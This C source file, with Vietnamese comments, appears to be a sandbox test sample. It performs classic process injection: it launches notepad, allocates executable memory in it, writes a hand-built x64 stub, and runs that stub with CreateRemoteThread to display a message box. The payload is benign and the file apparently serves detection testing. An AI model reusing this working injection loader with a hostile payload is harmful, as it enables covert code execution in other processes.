/*
 * g1_02_classic_msgbox.c  [PAYLOAD-CLASSIC TEST — third-party sandbox]
 *
 * Loader: GIỐNG HỆT g1_02_remote_thread (spawn notepad -> VirtualAllocEx ->
 * WriteProcessMemory -> CreateRemoteThread). Payload: stub x64 trong notepad
 * gọi MessageBoxA — cross-process code execution với payload classic.
 *
 * KHÔNG dùng cho benchmark — chỉ upload test.
 */
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#define OFFSET_STUB     0x000
#define OFFSET_PARAMS   0x100
#define OFFSET_TEXT     0x200
#define OFFSET_CAPTION  0x300

typedef struct _REMOTE_MSGBOX_PARAMS {
    UINT_PTR pfnMessageBoxA;   // 0x00
    UINT_PTR pText;            // 0x08
    UINT_PTR pCaption;         // 0x10
} REMOTE_MSGBOX_PARAMS;

static const unsigned char g_StubMsgBoxX64[] = {
    0x53,                               // push rbx
    0x48, 0x83, 0xEC, 0x28,             // sub rsp, 0x28
    0x48, 0x89, 0xCB,                   // mov rbx, rcx
    0x31, 0xC9,                         // xor ecx, ecx
    0x48, 0x8B, 0x53, 0x08,             // mov rdx, [rbx+8]
    0x4C, 0x8B, 0x43, 0x10,             // mov r8, [rbx+0x10]
    0x45, 0x31, 0xC9,                   // xor r9d, r9d
    0xFF, 0x13,                         // call qword ptr [rbx]
    0x31, 0xC0,                         // xor eax, eax
    0x48, 0x83, 0xC4, 0x28,             // add rsp, 0x28
    0x5B,                               // pop rbx
    0xC3                                // ret
};

int main(void) {
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    HMODULE hUser32 = LoadLibraryA("user32.dll");
    if (!hKernel32 || !hUser32) return EXIT_FAILURE;
    UINT_PTR pfnMessageBoxA = (UINT_PTR)GetProcAddress(hUser32, "MessageBoxA");
    if (!pfnMessageBoxA) return EXIT_FAILURE;

    /* 1. Spawn victim (notepad — self-spawned, controlled) */
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));
    char targetCmd[] = "notepad.exe";
    if (!CreateProcessA(NULL, targetCmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi))
        return EXIT_FAILURE;
    Sleep(300);

    /* 2. VirtualAllocEx RWX in notepad */
    LPVOID pRemoteBase = VirtualAllocEx(pi.hProcess, NULL, 4096,
                                        MEM_COMMIT | MEM_RESERVE,
                                        PAGE_EXECUTE_READWRITE);
    if (!pRemoteBase) { TerminateProcess(pi.hProcess, 1); return EXIT_FAILURE; }

    /* 3. Stub + params + strings -> notepad via WriteProcessMemory */
    REMOTE_MSGBOX_PARAMS params;
    params.pfnMessageBoxA = pfnMessageBoxA; /* user32 base same per-boot session */
    params.pText    = (UINT_PTR)((BYTE *)pRemoteBase + OFFSET_TEXT);
    params.pCaption = (UINT_PTR)((BYTE *)pRemoteBase + OFFSET_CAPTION);

    SIZE_T written = 0;
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_STUB,
                       g_StubMsgBoxX64, sizeof(g_StubMsgBoxX64), &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_PARAMS,
                       &params, sizeof(params), &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_TEXT,
                       "msgbox from injected notepad", 29, &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_CAPTION,
                       "G1_02_CLASSIC", 14, &written);

    /* 4. CreateRemoteThread -> stub executes INSIDE notepad */
    HANDLE hRemoteThread = CreateRemoteThread(pi.hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)((BYTE *)pRemoteBase + OFFSET_STUB),
        (LPVOID)((BYTE *)pRemoteBase + OFFSET_PARAMS), 0, NULL);
    if (!hRemoteThread) {
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }

    /* 5. Dialog blocks notepad — injector exits after 8s, kills victim */
    WaitForSingleObject(hRemoteThread, 8000);
    CloseHandle(hRemoteThread);
    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    return 0;
}
